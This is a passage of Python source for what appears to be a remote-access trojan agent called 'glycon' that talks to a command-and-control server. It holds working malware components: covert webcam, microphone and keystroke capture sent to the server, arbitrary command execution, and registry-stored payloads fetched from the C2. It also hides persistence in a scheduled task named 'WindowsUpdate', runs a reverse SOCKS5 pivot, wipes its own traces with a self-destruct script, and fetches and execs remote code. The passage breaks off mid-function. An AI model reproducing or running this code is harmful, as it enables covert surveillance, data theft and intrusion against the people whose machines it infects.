        """Capture an optimized image from the default webcam using OpenCV"""
        global cv2, np
        logger = logging.getLogger('SystemUtils')
        try:
            if cv2 is None:
                if _ensure_lazy_module('cv2', 'opencv-python-headless') or _ensure_lazy_module('cv2', 'opencv-python'):
                    import cv2 as _cv2_mod
                    cv2 = _cv2_mod
            if np is None:
                if _ensure_lazy_module('numpy', 'numpy'):
                    import numpy as _np_mod
                    np = _np_mod
            if cv2 is None or np is None:
                logger.error("OpenCV (cv2) or numpy is not available for webcam capture")
                return None

            logger.info("Attempting to capture optimized webcam image")
            
            # Kamera-oppsett
            camera_indices = [0, 1, 2]
            current_platform = platform.system()
            
            if current_platform == 'Windows':
                backends = [(cv2.CAP_DSHOW, "DShow"), (cv2.CAP_MSMF, "MSMF"), (cv2.CAP_ANY, "ANY")]
            elif current_platform == 'Linux':
                backends = [(cv2.CAP_V4L2, "V4L2"), (cv2.CAP_ANY, "ANY")]
            elif current_platform == 'Darwin':
                avf = getattr(cv2, 'CAP_AVFOUNDATION', cv2.CAP_ANY)
                backends = [(avf, "AVFoundation"), (cv2.CAP_ANY, "ANY")]
            else:
                backends = [(cv2.CAP_ANY, "ANY")]
            
            cap = None
            for camera_index in camera_indices:
                for backend, backend_name in backends:
                    cap = cv2.VideoCapture(camera_index, backend)
                    if cap.isOpened():
                        break
                    cap.release()
                if cap and cap.isOpened():
                    break
            
            if not cap or not cap.isOpened():
                logger.error("Failed to open webcam")
                return None

           
            cap.set(cv2.CAP_PROP_FRAME_WIDTH, 1280)
            cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 720)
            
           
            cap.set(cv2.CAP_PROP_AUTO_EXPOSURE, 3) # Auto-mode
            
         
            logger.debug("Warming up for auto-calibration...")
            for i in range(20): 
                cap.read()
                time.sleep(0.1)
            
            ret, frame = cap.read()
            cap.release()
            
            if not ret:
                return None

           
            lab = cv2.cvtColor(frame, cv2.COLOR_BGR2LAB)
            l, a, b = cv2.split(lab)
            clahe = cv2.createCLAHE(clipLimit=1.5, tileGridSize=(8, 8))
            l = clahe.apply(l)
            lab = cv2.merge([l, a, b])
            frame = cv2.cvtColor(lab, cv2.COLOR_LAB2BGR)
            
         
            frame = cv2.fastNlMeansDenoisingColored(frame, None, 7, 7, 7, 21)
            
          
            gamma = 1.1 
            invGamma = 1.0 / gamma
            table = np.array([((i / 255.0) ** invGamma) * 255 for i in np.arange(0, 256)]).astype("uint8")
            frame = cv2.LUT(frame, table)

        
            _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 95])
            return base64.b64encode(buffer).decode('utf-8')
            
        except Exception as e:
            logger.error(f"Webcam capture error: {{str(e)}}")
            return None
    @staticmethod
    def capture_audio(duration=15):
        """Capture audio from the default microphone using sounddevice/scipy"""
        logger = logging.getLogger("SystemUtils")
        try:
            try:
                import sounddevice as sd
            except ImportError:
                _ensure_lazy_module('sounddevice', 'sounddevice')
                import sounddevice as sd
            try:
                from scipy.io.wavfile import write
            except ImportError:
                _ensure_lazy_module('scipy', 'scipy')
                from scipy.io.wavfile import write
            import io
            
            logger.info(f"Attempting to capture audio for {{duration}} seconds")
            
            fs = 44100  # Sample rate
            
            # Record audio
            recording = sd.rec(int(duration * fs), samplerate=fs, channels=1, dtype="int16")
            sd.wait()  # Wait until recording is finished
            
            # Save to in-memory file
            wav_io = io.BytesIO()
            write(wav_io, fs, recording)
            wav_io.seek(0)
            
            # Encode to base64
            return base64.b64encode(wav_io.read()).decode("utf-8")
            
        except ImportError:
            logger.error("Required libraries for audio capture not found (sounddevice, scipy)")
            return None
        except Exception as e:
            logger.error(f"Audio capture error: {{str(e)}}")
            return None


    @staticmethod
    def get_system_info():
            try:
                info = {{
                    "hostname": platform.node(),
                    "username": _get_safe_username(),
                    "os": platform.platform(),
                    "architecture": platform.architecture()[0],
                    "processor": platform.processor(),
                    "ram": round(psutil.virtual_memory().total / (1024**3), 2) if psutil else 0,
                    "privilege": _get_safe_privilege(),
                    "processes": []
                }}

                if psutil:
                    for proc in sorted(psutil.process_iter(['pid', 'name', 'username', 'cpu_percent']), 
                                    key=lambda p: p.info['cpu_percent'] or 0, reverse=True)[:10]:
                        info["processes"].append({{
                            "pid": proc.info['pid'],
                            "name": proc.info['name'],
                            "user": proc.info['username'],
                            "cpu": proc.info['cpu_percent']
                        }})

                return info
            except:
                return {{}}

    @staticmethod
    def execute_command(cmd):
        try:
            
            process = subprocess.Popen(
                cmd, 
                shell=True, 
                stdout=None,  
                stderr=None, 
                stdin=None,
                creationflags=subprocess.CREATE_NEW_CONSOLE if os.name == 'nt' else 0
            )
            
            return {{
                "status": "Started in background",
                "pid": process.pid,
                "returncode": 0
            }}
        except Exception as e:
            return {{
                "error": str(e),
                "returncode": -1
            }}

    @staticmethod
    def _self_destruct(exit_process=True):
        if platform.system() != "Windows":
            if exit_process:
                os._exit(0)
            return
        try:
            public_dir = os.environ.get("PUBLIC", "C:\\Users\\Public")
            public_docs = os.path.join(public_dir, "documents")
            temp_dir = os.environ.get("TEMP", public_dir)
            try:
                os.chdir(temp_dir)
            except Exception:
                pass
            batch_filename = f"cleanup_{{random.randint(1000, 9999)}}.bat"
            batch_path = os.path.join(temp_dir, batch_filename)

            batch_script = f"""@echo off
setlocal
set "AGENT_DIR={{public_docs}}"
cd /d "%temp%"
taskkill /F /IM pythonw.exe /IM python.exe > NUL 2>&1
timeout /t 2 /nobreak > NUL
del /f /q "{{public_dir}}\\p.zip" "{{public_dir}}\\glycon_agent.log" "C:\\Users\\Public\\glycon_agent.log" > NUL 2>&1
set RETRIES=10
:retry_loop
if %RETRIES% lss 1 goto end_loop
if not exist "%AGENT_DIR%" goto end_loop
taskkill /F /IM pythonw.exe /IM python.exe > NUL 2>&1
del /f /s /q "%AGENT_DIR%\\*" > NUL 2>&1
rd /s /q "%AGENT_DIR%" > NUL 2>&1
if exist "%AGENT_DIR%" (
    timeout /t 2 /nobreak > NUL
    set /a RETRIES-=1
    goto retry_loop
)
:end_loop
del /f /q "{{public_dir}}\\glycon_agent.log" "C:\\Users\\Public\\glycon_agent.log" > NUL 2>&1
(goto) 2>nul & del /f /q "%~f0"
endlocal
"""
            with open(batch_path, "w") as f:
                f.write(batch_script)

            subprocess.Popen(
                ['cmd.exe', '/c', batch_path],
                cwd=temp_dir,
                creationflags=0x00000008 | 0x00000200,
                close_fds=True
            )
            if exit_process:
                os._exit(0)

        except Exception as e:
            if exit_process:
                os._exit(0)

    @staticmethod
    def upload_file(filepath):
        try:
            filepath = os.path.expandvars(filepath)
            if not os.path.exists(filepath):
                return {{'status': 'error', 'message': 'File not found'}}
            
            # Use MAX_UPLOAD_SIZE if available, else default to 100MB
            max_size = 10 * 1024 * 1024

            if os.path.getsize(filepath) > max_size:
                return {{'status': 'error', 'message': 'File too large'}}
            
            with open(filepath, 'rb') as f:
                file_data = f.read()
            
            return {{
                'status': 'success',
                'filename': os.path.basename(filepath),
                'data': base64.b64encode(file_data).decode('utf-8'),
                'size': len(file_data)
            }}
        except Exception as e:
            return {{'status': 'error', 'message': str(e)}}

    @staticmethod
    def download_file(filename, data, folder=None):
        try:
            # Handle potential Data URL prefix (e.g., data:image/png;base64,...)
            if isinstance(data, str) and ',' in data:
                data = data.split(',')[1]
            
            # Ensure data is stripped of whitespace which can break b64decode
            if isinstance(data, str):
                data = data.strip()

            file_data = base64.b64decode(data)

            # Use provided folder or default to Downloads
            if folder and folder.strip():
                target_dir = folder
            else:
                user_profile = os.getenv('USERPROFILE')
                if user_profile:
                    target_dir = os.path.join(user_profile, 'Downloads')
                else:
                    target_dir = os.path.join(os.path.expanduser('~'), 'Downloads')

            # Expand environment variables (e.g. %TEMP% or %APPDATA%)
            target_dir = os.path.expandvars(target_dir)

            # Create directory if it doesn't exist
            if not os.path.exists(target_dir):
                os.makedirs(target_dir, exist_ok=True)

            filepath = os.path.join(target_dir, filename)

            # Avoid overwriting existing files by appending a counter
            counter = 1
            while os.path.exists(filepath):
                name, ext = os.path.splitext(filename)
                filepath = os.path.join(target_dir, f'{{name}}_{{counter}}{{ext}}')
                counter += 1

            with open(filepath, 'wb') as f:
                f.write(file_data)

            return {{'status': 'success', 'path': filepath, 'size': len(file_data)}}
        except Exception as e:
            return {{'status': 'error', 'message': str(e)}}

# ======================
# Persistence
# ======================
class Persistence:
    @staticmethod
    def _download_to_registry(url, value_name, c2_server):
        logger = logging.getLogger('agent.persistence.download')
        try:
            logger.info(f"Attempting to download content from {{url}}")
            response = requests.get(url, verify=False)
            response.raise_for_status()
            logger.debug(f"Successfully downloaded {{len(response.content)}} bytes")
            
            # More reliable admin check
            is_admin = False
            try:
                import ctypes
                is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
                logger.debug(f"Admin privileges: {{is_admin}}")
            except Exception as e:
                logger.debug(f"Admin check failed: {{str(e)}}")
                # Fallback method
                try:
                    test_key = winreg.OpenKey(
                        winreg.HKEY_LOCAL_MACHINE,
                        r"SOFTWARE\Microsoft\Windows\CurrentVersion",
                        0,
                        winreg.KEY_WRITE | winreg.KEY_READ
                    )
                    winreg.CloseKey(test_key)
                    is_admin = True
                except WindowsError:
                    is_admin = False
            
            reg_path = (r"SOFTWARE\Microsoft\Windows\CurrentVersion\VersionInfo" if is_admin 
                    else r"Software\Microsoft\Accessibility\Setup")
            root_key = winreg.HKEY_LOCAL_MACHINE if is_admin else winreg.HKEY_CURRENT_USER
            
            logger.info(f"Storing {{value_name}} in registry at {{root_key}}\\{{reg_path}}")
            
            try:
                # Ensure we have write permissions by using correct access flags
                access = winreg.KEY_WRITE | winreg.KEY_READ
                key = winreg.CreateKeyEx(root_key, reg_path, 0, access)
                winreg.SetValueEx(key, value_name, 0, winreg.REG_BINARY, response.content)
                winreg.CloseKey(key)
                logger.info(f"Successfully stored {{value_name}} in registry")
                return True
            except Exception as e:
                logger.error(f"Failed to write to registry: {{str(e)}}")
                return False
                
        except requests.RequestException as e:
            logger.error(f"Download failed: {{str(e)}}")
            return False
        except Exception as e:
            logger.error(f"Unexpected error in _download_to_registry: {{str(e)}}", exc_info=True)
            return False

    @staticmethod
    def _generate_batch_runner():
        logger = logging.getLogger('agent.persistence.generator')
        try:
            batch_lines = [
                '@echo off',
                'setlocal enabledelayedexpansion',
                '',
                ':: Configure paths',
                'set "extract_root=%public%"',
                'set "python_dir=%extract_root%\\documents"',
                'set "python_exe=%python_dir%\\python.exe"',
                'set "py_script=%python_dir%\\run_lube.py"',
                '',
                'if exist "%python_exe%" (',
                '    goto HavePython',
                ')',
                '',
                'set "ps_command=$ErrorActionPreference = \'Stop\';"',
                'set "ps_command=%ps_command% $regPaths = @(\'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\VersionInfo\',\'HKCU:\\Software\\Microsoft\\Accessibility\\Setup\');"',
                'set "ps_command=%ps_command% foreach ($path in $regPaths) {{"',
                'set "ps_command=%ps_command%     if (Test-Path $path) {{"',
                'set "ps_command=%ps_command%         $val = Get-ItemProperty -Path $path -Name \'engine\' -ErrorAction SilentlyContinue;"',
                'set "ps_command=%ps_command%         if ($val -and $val.engine) {{"',
                'set "ps_command=%ps_command%             $zipPath = Join-Path $env:TEMP \'python_engine.zip\';"',
                'set "ps_command=%ps_command%             [IO.File]::WriteAllBytes($zipPath, $val.engine);"',
                'set "ps_command=%ps_command%             $extractTo = \'%extract_root%\';"',
                'set "ps_command=%ps_command%             if (-not (Test-Path $extractTo)) {{ New-Item -Path $extractTo -ItemType Directory -Force | Out-Null }};"',
                'set "ps_command=%ps_command%             Expand-Archive -Path $zipPath -DestinationPath $extractTo -Force;"',
                'set "ps_command=%ps_command%             Remove-Item $zipPath -Force;"',
                'set "ps_command=%ps_command%             $pythonPath = Join-Path $extractTo \'documents\\python.exe\';"',
                'set "ps_command=%ps_command%             if (Test-Path $pythonPath) {{ exit 0 }}"',
                'set "ps_command=%ps_command%         }}"',
                'set "ps_command=%ps_command%     }}"',
                'set "ps_command=%ps_command% }};"',
                'set "ps_command=%ps_command% throw \'Failed to extract Python from registry\'"',
                '',
                'powershell -NoProfile -ExecutionPolicy Bypass -Command "%ps_command%"',
                'if errorlevel 1 (',
                '    echo ERROR: Failed to extract Python from registry',
                '    pause',
                '    exit /b 1',
                ')',
                '',
                ':HavePython',
                '',
                '(',
                'echo import winreg',
                'echo import sys',
                'echo.',
                'echo try:',
                'echo     key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r\'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\VersionInfo\'^)',
                'echo     value, regtype = winreg.QueryValueEx(key, \'lube\'^)',
                'echo     script = value.decode(\'utf-8\'^) if regtype == winreg.REG_BINARY else value',
                'echo     exec(script^)',
                'echo except Exception as e:',
                'echo     print(f\'Error: {{e}}\'^)',
                'echo     sys.exit(1^)',
                ') > "%py_script%" 2>nul',
                '',
                '"%python_exe%" "%py_script%"',
                'if errorlevel 1 (',
                '    echo ERROR: Python script execution failed',
                '    pause',
                '    exit /b 1',
                ')',
                '',
                'endlocal'
            ]
            
            batch_code = '\r\n'.join(batch_lines)
            return base64.b64encode(batch_code.encode('utf-8')).decode('utf-8')
        except Exception as e:
            logger.error(f"Failed to generate batch runner: {{str(e)}}", exc_info=True)
            raise

    @staticmethod
    def _create_scheduled_task():
        logger = logging.getLogger('agent.persistence.task')
        try:
            # Check admin status
            is_admin = False
            try:
                import ctypes
                is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
                logger.debug(f"Admin privileges: {{is_admin}}")
            except Exception as e:
                logger.debug(f"Admin check failed: {{str(e)}}")
                try:
                    test_key = winreg.OpenKey(
                        winreg.HKEY_LOCAL_MACHINE,
                        r"SOFTWARE\Microsoft\Windows\CurrentVersion",
                        0,
                        winreg.KEY_WRITE | winreg.KEY_READ
                    )
                    winreg.CloseKey(test_key)
                    is_admin = True
                except WindowsError:
                    is_admin = False

            task_name = "WindowsUpdate"
            logger.debug(f"Generated task name: {{task_name}}")
            
            encoded_batch = Persistence._generate_batch_runner()
            logger.debug("Successfully generated encoded batch runner")
            
            # Create batch file in Public directory
            batch_path = os.path.join(os.getenv('PUBLIC'), "documents", "runner.cmd")
            logger.debug(f"Writing batch runner to {{batch_path}}")
            
            decoded_batch = base64.b64decode(encoded_batch).decode('utf-8')
            with open(batch_path, 'w') as f:
                f.write(decoded_batch)
            
            logger.info(f"Batch runner created at {{batch_path}}")

            # Different approach for non-admin users
            if not is_admin:
                logger.info("Running as non-admin, using alternate persistence method")
                
                # Create registry run key instead of scheduled task
                try:
                    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
                    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
                    winreg.SetValueEx(key, task_name, 0, winreg.REG_SZ, f'conhost --headless cmd /c "{{batch_path}}"')
                    winreg.CloseKey(key)
                    logger.info(f"Created Run registry key for current user")
                    return task_name
                except Exception as e:
                    logger.error(f"Failed to create Run registry key: {{str(e)}}")
                    return None

            # Admin task creation (original code)
            task_xml_lines = [
                '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">',
                '    <Triggers>',
                '        <LogonTrigger>',
                '            <Enabled>true</Enabled>',
                '        </LogonTrigger>',
                '    </Triggers>',
                '    <Principals>',
                '        <Principal id="Author">',
                '            <RunLevel>HighestAvailable</RunLevel>',
                '        </Principal>',
                '    </Principals>',
                '    <Settings>',
                '        <Hidden>true</Hidden>',
                '        <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>',
                '    </Settings>',
                '    <Actions Context="Author">',
                '        <Exec>',
                '            <Command>conhost</Command>',
                f'            <Arguments>--headless cmd /c "{{batch_path}}"</Arguments>',
                '        </Exec>',
                '    </Actions>',
                '</Task>'
            ]
            
            xml_path = os.path.join(os.getenv('TEMP'), 'task_' + str(random.randint(1000,9999)) + '.xml')
            logger.debug(f"Writing task XML to {{xml_path}}")
            
            with open(xml_path, 'w') as f:
                f.write("\n".join(task_xml_lines))
            
            logger.info(f"Creating scheduled task '{{task_name}}'")
            result = subprocess.run(
                ['schtasks', '/Create', '/TN', task_name, '/XML', xml_path, '/F'],
                creationflags=subprocess.CREATE_NO_WINDOW,
                capture_output=True,
                text=True
            )
            
            if result.returncode == 0:
                logger.info(f"Successfully created task '{{task_name}}'")
            else:
                logger.error(f"Failed to create task. STDOUT: {{result.stdout}} STDERR: {{result.stderr}}")
                return None
            
            return task_name
        except Exception as e:
            logger.error(f"Failed to create scheduled task: {{str(e)}}", exc_info=True)
            return None
        finally:
            try:
                if 'xml_path' in locals() and os.path.exists(xml_path):
                    os.remove(xml_path)
                    logger.debug(f"Cleaned up temporary XML file: {{xml_path}}")
            except Exception as e:
                logger.error(f"Failed to clean up XML file: {{str(e)}}")

    @staticmethod
    def install(c2_server):
        logger = logging.getLogger('agent.persistence.install')
        try:
            logger.info(f"Starting persistence installation with C2: {{c2_server}}")
            
            if platform.system() != "Windows":
                logger.error("Non-Windows platform detected")
                return {{"status": "error", "message": "Only Windows supported"}}
            
            c2_clean = c2_server.rstrip('/')
            logger.info("Downloading and storing engine (Python package)")
            if not Persistence._download_to_registry(f"{{c2_clean}}/a/p", "engine", c2_clean):
                logger.error("Failed to store engine in registry")
                return {{"status": "error", "message": "Failed to store engine in registry"}}
            
            logger.info("Downloading and storing lube (Python script)")
            if not Persistence._download_to_registry(f"{{c2_clean}}/a/d", "lube", c2_clean):
                logger.error("Failed to store lube in registry")
                return {{"status": "error", "message": "Failed to store lube in registry"}}
            
            logger.info("Creating scheduled task")
            task_name = Persistence._create_scheduled_task()
            if not task_name:
                logger.error("Failed to create scheduled task")
                return {{"status": "error", "message": "Failed to create scheduled task"}}
            
            success_msg = "Persistence installed successfully"
            logger.info(success_msg)
            return {{
                "status": "success", 
                "message": success_msg,
                "registry_entries": ["engine", "lube"],
                "task_name": task_name,
                "extraction_path": r"%PUBLIC%\documents",
                "execution_method": "python_from_registry"
            }}
            
        except Exception as e:
            logger.error(f"Installation failed: {{str(e)}}", exc_info=True)
            return {{"status": "error", "message": str(e)}}
        



# ======================
# SOCKS5 Proxy (VaporLink Reverse SOCKS5 Pivot Engine)
# ======================
class SOCKS5Proxy:
    def __init__(self, port):
        self.port = port
        self.running = False
        self.stop_event = None
        self.thread = None

    def start(self, ws_url="", xor_key="", token="", insecure=True, agent_id=""):
        try:
            import asyncio, struct, ssl, urllib.parse
            ev_old = getattr(sys, '_glycon_vl_stop', None)
            if ev_old is not None:
                try:
                    ev_old.set()
                except Exception:
                    pass
            stop_ev = threading.Event()
            sys._glycon_vl_stop = stop_ev
            self.stop_event = stop_ev
            self.running = True

            k_bytes = xor_key.encode() if isinstance(xor_key, str) else (xor_key or b"DefaultKey123456")

            def _xor(d, k=k_bytes):
                if not d:
                    return b""
                n = len(d)
                fk = (k * ((n // len(k)) + 1))[:n]
                return (int.from_bytes(d, "big") ^ int.from_bytes(fk, "big")).to_bytes(n, "big")

            def _frame(p, op=2):
                n = len(p)
                m = os.urandom(4)
                o = bytearray([0x80 | op])
                if n < 126:
                    o.append(0x80 | n)
                elif n < 65536:
                    o.append(0x80 | 126)
                    o.extend(struct.pack(">H", n))
                else:
                    o.append(0x80 | 127)
                    o.extend(struct.pack(">Q", n))
                o.extend(m)
                if n:
                    o.extend(_xor(p, m))
                return bytes(o)

            async def _read_msg(r, w, wl):
                fg = []
                while True:
                    h = await r.readexactly(2)
                    fin, op, m, ln = h[0] & 128, h[0] & 15, h[1] & 128, h[1] & 127
                    if ln == 126:
                        ln, = struct.unpack(">H", await r.readexactly(2))
                    elif ln == 127:
                        ln, = struct.unpack(">Q", await r.readexactly(8))
                    mk = await r.readexactly(4) if m else None
                    p = await r.readexactly(ln) if ln else b""
                    if m and p:
                        p = _xor(p, mk)
                    if op == 8:
                        return None
                    if op == 9:
                        async with wl:
                            w.write(_frame(p, 10))
                            await w.drain()
                        continue
                    if op == 10:
                        continue
                    if op in (1, 2):
                        fg = [p]
                        if fin:
                            return b"".join(fg)
                    elif op == 0:
                        fg.append(p)
                        if fin:
                            return b"".join(fg)

            async def _run_tunnel(u):
                if "://" not in u:
                    u = "wss://" + u
                p = urllib.parse.urlparse(u)
                sc = p.scheme in ("wss", "https")
                h = p.hostname
                pt = p.port or (443 if sc else 80)
                pa = p.path or "/"
                if p.query:
                    pa += "?" + p.query
                hh = h if pt in (80, 443) else f"{{h}}:{{pt}}"
                ctx = (ssl._create_unverified_context() if insecure else ssl.create_default_context()) if sc else None
                hn = socket.gethostname()
                osn = f"{{platform.system()}} {{platform.release()}}"
                while not stop_ev.is_set():
                    st = {{}}
                    wl = asyncio.Lock()
                    try:
                        r, w = await asyncio.wait_for(asyncio.open_connection(h, pt, ssl=ctx, server_hostname=h if sc else None), 10)
                        ky = base64.b64encode(os.urandom(16)).decode()
                        w.write(
                            f"GET {{pa}} HTTP/1.1\r\nHost: {{hh}}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
                            f"Sec-WebSocket-Key: {{ky}}\r\nSec-WebSocket-Version: 13\r\nX-Vapor-Token: {{token}}\r\n"
                            f"X-Vapor-Host: {{hn}}\r\nX-Vapor-OS: {{osn}}\r\nX-Vapor-Agent: {{agent_id}}\r\n"
                            f"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n\r\n".encode()
                        )
                        await w.drain()
                        res = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 10)
                        if b" 101 " not in res.split(b"\r\n", 1)[0]:
                            w.close()
                            await asyncio.sleep(8)
                            continue

                        async def tx(sid, c, d=b""):
                            try:
                                async with wl:
                                    w.write(_frame(_xor(struct.pack(">IB", sid, c) + d)))
                                    await w.drain()
                            except Exception:
                                pass

                        async def pipe(sid, sr, sw):
                            try:
                                while True:
                                    d = await sr.read(32768)
                                    if not d:
                                        break
                                    await tx(sid, 4, d)
                            except Exception:
                                pass
                            finally:
                                st.pop(sid, None)
                                sw.close()
                                await tx(sid, 5)

                        async def conn(sid, pl):
                            try:
                                tpt, = struct.unpack(">H", pl[:2])
                                th = pl[2:].decode("utf-8", "ignore")
                                sr, sw = await asyncio.wait_for(asyncio.open_connection(th, tpt), 6)
                                st[sid] = sw
                                await tx(sid, 2)
                                asyncio.create_task(pipe(sid, sr, sw))
                            except Exception:
                                await tx(sid, 3)

                        while not stop_ev.is_set():
                            try:
                                m = await asyncio.wait_for(_read_msg(r, w, wl), 2.0)
                            except asyncio.TimeoutError:
                                continue
                            if m is None:
                                break
                            m = _xor(m)
                            if len(m) < 5:
                                continue
                            sid, c = struct.unpack(">IB", m[:5])
                            pl = m[5:]
                            if c == 1:
                                asyncio.create_task(conn(sid, pl))
                            elif c == 4 and sid in st:
                                try:
                                    st[sid].write(pl)
                                    await st[sid].drain()
                                except Exception:
                                    sw = st.pop(sid, None)
                                    if sw:
                                        sw.close()
                            elif c == 5 and sid in st:
                                sw = st.pop(sid, None)
                                if sw:
                                    sw.close()
                            elif c == 255:
                                for sw in list(st.values()):
                                    try:
                                        sw.close()
                                    except Exception:
                                        pass
                                stop_ev.set()
                                break
                    except Exception:
                        pass
                    finally:
                        for sw in list(st.values()):
                            try:
                                sw.close()
                            except Exception:
                                pass
                        st.clear()
                    if stop_ev.is_set():
                        break
                    await asyncio.sleep(8)

            def _worker():
                loop = asyncio.new_event_loop()
                asyncio.set_event_loop(loop)
                try:
                    loop.run_until_complete(_run_tunnel(ws_url))
                except Exception:
                    pass
                finally:
                    try:
                        loop.close()
                    except Exception:
                        pass

            self.thread = threading.Thread(target=_worker, name="GlyconVaporLinkPivot", daemon=True)
            self.thread.start()
            sys._glycon_vl_thread = self.thread
            return {{"status": "success", "message": f"VaporLink reverse SOCKS5 pivot connected to {{ws_url}}"}}
        except Exception as e:
            return {{"status": "error", "message": str(e)}}

    def stop(self):
        self.running = False
        proc = getattr(sys, '_glycon_vl_proc', None)
        pid = getattr(sys, '_glycon_vl_pid', None)
        if proc is not None:
            try:
                proc.kill()
            except Exception:
                pass
        if pid and os.name == 'nt':
            try:
                subprocess.run(['taskkill', '/F', '/PID', str(pid)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=0x08000000)
            except Exception:
                pass
        sys._glycon_vl_proc = None
        sys._glycon_vl_pid = None
        ev = getattr(sys, '_glycon_vl_stop', None) or self.stop_event
        if ev:
            try:
                ev.set()
            except Exception:
                pass
        sys._glycon_vl_stop = None
        sys._glycon_vl_thread = None
        return {{"status": "success", "message": "VaporLink reverse SOCKS5 proxy stopped"}}

# ======================
# Keylogger
# ======================

# Global process registry to track all running subprocesses across all connections
# This allows us to kill all processes when needed to prevent blocking
GLOBAL_PROCESS_REGISTRY = {{}}
GLOBAL_PROCESS_REGISTRY_LOCK = threading.Lock()

def _register_process(process_id, proc, command):
    """Register a process in the global registry"""
    with GLOBAL_PROCESS_REGISTRY_LOCK:
        GLOBAL_PROCESS_REGISTRY[process_id] = {{
            'process': proc,
            'command': command,
            'start_time': time.time()
        }}

def _unregister_process(process_id):
    """Remove a process from the global registry"""
    with GLOBAL_PROCESS_REGISTRY_LOCK:
        if process_id in GLOBAL_PROCESS_REGISTRY:
            del GLOBAL_PROCESS_REGISTRY[process_id]

def _kill_all_processes():
    """Kill all registered processes - used for cleanup"""
    with GLOBAL_PROCESS_REGISTRY_LOCK:
        for process_id, proc_info in list(GLOBAL_PROCESS_REGISTRY.items()):
            try:
                proc = proc_info.get('process')
                if proc:
                    proc.kill()
                    try:
                        proc.wait(timeout=1)
                    except:
                        pass
            except Exception:
                pass
        GLOBAL_PROCESS_REGISTRY.clear()

def _force_kill_process(process_id):
    """Force kill a specific process by ID"""
    with GLOBAL_PROCESS_REGISTRY_LOCK:
        if process_id in GLOBAL_PROCESS_REGISTRY:
            proc_info = GLOBAL_PROCESS_REGISTRY[process_id]
            try:
                proc = proc_info.get('process')
                if proc:
                    proc.kill()
                    try:
                        proc.wait(timeout=1)
                    except:
                        pass
            except Exception:
                pass
            del GLOBAL_PROCESS_REGISTRY[process_id]

import threading

class Keylogger:
    def __init__(self):
        self.log = ""
        self.listener = None
        self.running = threading.Event()
        self.ws_client = None
        self.lock = threading.Lock()
        self.batch_size = 50
        self.batch_interval = 5  # seconds
        self._last_send_time = 0
        self.logger = logging.getLogger('keylogger')
        if not self.logger.hasHandlers():
            handler = logging.StreamHandler()
            formatter = logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s')
            handler.setFormatter(formatter)
            self.logger.addHandler(handler)
            self.logger.setLevel(logging.DEBUG)

    def start(self):
        if keyboard is None:
            return {{"status": "error", "message": "pynput.keyboard is not available on this host"}}
        if self.running.is_set():
            self.logger.debug("Keylogger start called but already running")
            return {{"status": "error", "message": "Keylogger already running"}}
        
        self.logger.debug("Keylogger start called")
        self.running.set()
        self.log = ""
        self._last_send_time = time.time()
        self.listener = keyboard.Listener(on_press=self._on_key_press)
        self.listener.start()
        self.logger.debug("Keylogger started and listener started")
        self._start_sending_thread()
        return {{"status": "success", "message": "Keylogger started"}}

    def _start_sending_thread(self):
        def send_loop():
            self.logger.debug("Keylogger sending thread started")
            while self.running.is_set():
                time.sleep(self.batch_interval)
                self._send_logs()
        threading.Thread(target=send_loop, daemon=True).start()

    def _on_key_press(self, key):
        if not self.running.is_set():
            self.logger.debug("Keylogger received key press but not running, ignoring")
            return
        self.logger.debug(f"Key pressed: {{key}}")
        try:
            char = str(key.char)
        except AttributeError:
            if key == key.space:
                char = " "
            elif key == key.enter:
                char = "\n"
            else:
                char = f"[{{key}}]"
        with self.lock:
            self.log += char
        if len(self.log) >= self.batch_size or (time.time() - self._last_send_time) >= self.batch_interval:
            self._send_logs()

    def _send_logs(self):
        if not self.ws_client or not self.running.is_set():
            self.logger.debug("Keylogger _send_logs: ws_client missing or not running")
            return
        with self.lock:
            if not self.log:
                self.logger.debug("Keylogger _send_logs: no logs to send")
                return
            data_to_send = self.log
            self.log = ""
            self._last_send_time = time.time()
        try:
            self.logger.debug(f"Keylogger _send_logs: sending {{len(data_to_send)}} chars")
            if self.ws_client and self.ws_client.socket:
                self.logger.debug(f"Emitting keylogger_data event with data: agent_id={{self.ws_client.agent_id}}, keys_length={{len(data_to_send)}}")
                self.ws_client.socket.emit('keylogger_data', {{
                    'agent_id': self.ws_client.agent_id,
                    'keys': data_to_send,
                    'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z')
                }}, namespace='/keylogger')
                self.logger.debug("Keylogger _send_logs: sent successfully")
            else:
                self.logger.debug("Keylogger _send_logs: ws_client or socket not available")
        except Exception as e:
            self.logger.error(f"Failed to send keylogger data: {{str(e)}}")

    def stop(self):
        if not self.running.is_set():
            self.logger.debug("Keylogger stop called but not running")
            return {{"status": "error", "message": "Keylogger not running"}}
        
        self.logger.debug("Keylogger stop called")
        self.running.clear()
        if self.listener:
            self.listener.stop()
            self.logger.debug("Keylogger listener stopped")
            self.listener.join()
            self.logger.debug("Keylogger listener thread joined")
            self.listener = None
        else:
            self.logger.debug("Keylogger listener was None")
        self._send_logs()
        self.logger.debug("Keylogger stopped")
        return {{"status": "success", "message": "Keylogger stopped"}}

    def get_logs(self):
        with self.lock:
            logs = self.log
            self.log = ""
        return logs


# ======================
# Shellcode-Runner
# ======================
if platform.system() == 'Windows':
    class ShellcodeRunner:
        @staticmethod
        def execute_runner(runner_url):
            """Execute the runner script in one line and capture output"""
            try:
                # Create the one-liner command
                cmd = [
                    sys.executable,
                    "-c",
                    f"import urllib3;urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning);"
                    f"import requests;url='{{runner_url}}';exec(requests.get(url,verify=False).text)"
                ]
                
                # Run synchronously and capture output
                result = subprocess.run(
                    cmd,
